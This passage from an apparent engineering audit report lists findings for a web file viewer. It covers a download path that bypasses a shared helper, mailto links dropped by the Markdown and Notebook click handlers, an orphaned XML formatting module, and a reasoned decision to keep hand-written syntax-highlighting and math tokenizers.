- **Why Worth Fixing (or Leaving Alone):** Adding `dir="ltr"` + `unicode-bidi: isolate` on `.math-inline`, `.math-display`, `.katex`, `<pre><code>`, and non-plain-text `CodeTextViewerView` containers is an isolated 10-line change that prevents subtle math/code corruption in both current `dir="auto"` Markdown/Notebooks and upcoming Goal 11 RTL views.
- **Cross-Track Pings:** `@t5-ux` (mirror this `dir="ltr"` isolation contract in `UI_REBUILD_FEEDBACK.md` for Goal 11).

### [T3A-15] `MaterialViewerModal` bypasses `downloadBlob` with MIME-overridden preview `blobUrl`, and Markdown/Notebook link handlers silently drop `mailto:` links
- **Severity:** S2
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/viewer/MaterialViewerModal.tsx:L41-L51`, `src/components/viewer/useStoredFileLoader.ts:L106-L116`, `src/components/viewer/markdown/MarkdownViewerView.tsx:L257-L291`, `src/components/viewer/markdown/NotebookViewerView.tsx:L479-L513`
- **Category:** Consistency
- **Evidence & Failure Mode:**
  1. `MaterialViewerModal.tsx:L41-L51` manually creates `<a href={blobUrl} download={readyName}>` instead of calling shared `downloadBlob(fileLoadState.source.blob, readyName)` (`src/lib/browserDownload.ts`). Because `useStoredFileLoader.ts:L109-L110` re-wraps `.xml`, `.json`, `.py`, and other `code-text` files in `new Blob([record.blob], { type: 'text/plain;charset=utf-8' })`, downloading from `blobUrl` instead of the original `source.blob` can cause mobile Safari/Chromium to append `.txt` to non-`.txt` filenames.
  2. `htmlSanitize.ts:L38` explicitly allowlists `mailto:` in `SAFE_URI_REGEX`, yet `MarkdownViewerView.tsx:L262-L291` and `NotebookViewerView.tsx:L484-L513` call `event.preventDefault()` on every `<a>` click and only handle `#hash` or `normalizeSafeHttpUrl(href)`, causing `mailto:` instructor/TA links in `.md` and `.ipynb` files to do nothing when clicked.
- **Why Worth Fixing (or Leaving Alone):** Reusing `downloadBlob(source.blob, readyName)` fixes a Reuse-First violation and preserves original file extensions on mobile downloads; routing `^mailto:` links through `ConfirmDialog` (`variant="external"`) makes sanitized `mailto:` anchors functional.
- **Cross-Track Pings:** None

### [T3A-16] Orphaned 218-line `xmlFormat.ts` module and unused runtime exports in viewer/validation modules
- **Severity:** S3
- **Disposition:** FIX-NOW
- **Effort / Radius:** XS — Isolated
- **Location:** `src/components/viewer/code/xmlFormat.ts:L1-L218`, `src/components/viewer/viewerRegistry.ts:L91`, `src/lib/materialValidation.ts:L96`, `src/components/viewer/markdown/notebookTypes.ts:L29`, `src/components/viewer/markdown/notebookTypes.ts:L60`, `src/components/viewer/markdown/notebookTypes.ts:L185`
- **Category:** Dead-Code
- **Evidence & Failure Mode:** `src/components/viewer/code/xmlFormat.ts` (`formatJsonPretty` and `formatXmlPretty`, 218 lines) has **zero runtime callers anywhere in `src/`**—it is imported only by `src/components/viewer/code/__tests__/CodeTextViewerView.test.tsx:L4, L35-L56`, which hid it from the automated unused-export scan in `00-baseline-metrics.md` §6. Additionally, `getNotebookKernelLabel` (`notebookTypes.ts:L185`) has zero runtime or test callers, while `VIEWER_REGISTRY` (`viewerRegistry.ts:L91`), `RASTER_IMAGE_EXTENSIONS` (`materialValidation.ts:L96`), `NotebookOutputSchema` (`notebookTypes.ts:L29`), and `NotebookCellSchema` (`notebookTypes.ts:L60`) are exported only internally or for tests.
- **Why Worth Fixing (or Leaving Alone):** Removing the dead 218-line `xmlFormat.ts` module (and its orphaned test block) plus `getNotebookKernelLabel` trims dead maintenance surface cleanly under `docs/CODE_QUALITY.md` §4 (`NotebookOutputSchema` and `NotebookCellSchema` can drop `export` if unused by tests, while keeping test-imported constants only where needed).
- **Cross-Track Pings:** `@t6-hygiene` (resolves T3A's share of `00-baseline-metrics.md:L144-L157` plus the hidden `xmlFormat.ts` dead file).

### [T3A-17] Retain zero-dependency `syntaxHighlight.ts` (932 LOC) and `mathRender.ts` tokenizers without splitting or third-party replacement
- **Severity:** S3
- **Disposition:** LEAVE-ALONE
- **Effort / Radius:** M — Isolated
- **Location:** `src/lib/syntaxHighlight.ts:L1-L931`, `src/lib/mathRender.ts:L18-L185`
- **Category:** Technique-ROI
- **Evidence & Failure Mode:** `src/lib/syntaxHighlight.ts` (`932` lines) exceeds `docs/CODE_QUALITY.md` §1's ~300–450-line soft limit (`00-baseline-metrics.md:L110`). Line-by-line review of all 6 language tokenizers in `syntaxHighlight.ts` (`json`, `code`, `markup`, `yaml`, `toml`, `log`) and delimiter scanners in `mathRender.ts` confirmed: (a) sticky `/y` regexes and single-line negated character classes avoid catastrophic backtracking (`ReDoS`), (b) negative-lookahead flags (`noMoreDoubleDollar`, `noMoreBracketClose`, `noMoreParenClose` at `mathRender.ts:L31-L33`) prevent `O(N^2)` rescanning on unclosed math delimiters, (c) KaTeX enforces `trust: false`, `maxSize: 20`, and `maxExpand: 1000` (`mathRender.ts:L176-L185`), and (d) all syntax tokens render as escaped React text nodes (`tokenizedLineSearch.tsx:L52-L142`) rather than raw HTML.
- **Why Worth Fixing (or Leaving Alone):** Splitting 6 pure, well-tested line-state functions across sub-files adds module indirection with zero runtime or bundle win, while swapping in Prism, Highlight.js, or Shiki would add 60–300 kB to viewer chunks and replace safe React text-node rendering with raw `innerHTML` string pipelines (*"Old Resolved Bugs > New Uncaught Ones"*, `CHARTER.md` §1.3).
- **Cross-Track Pings:** None
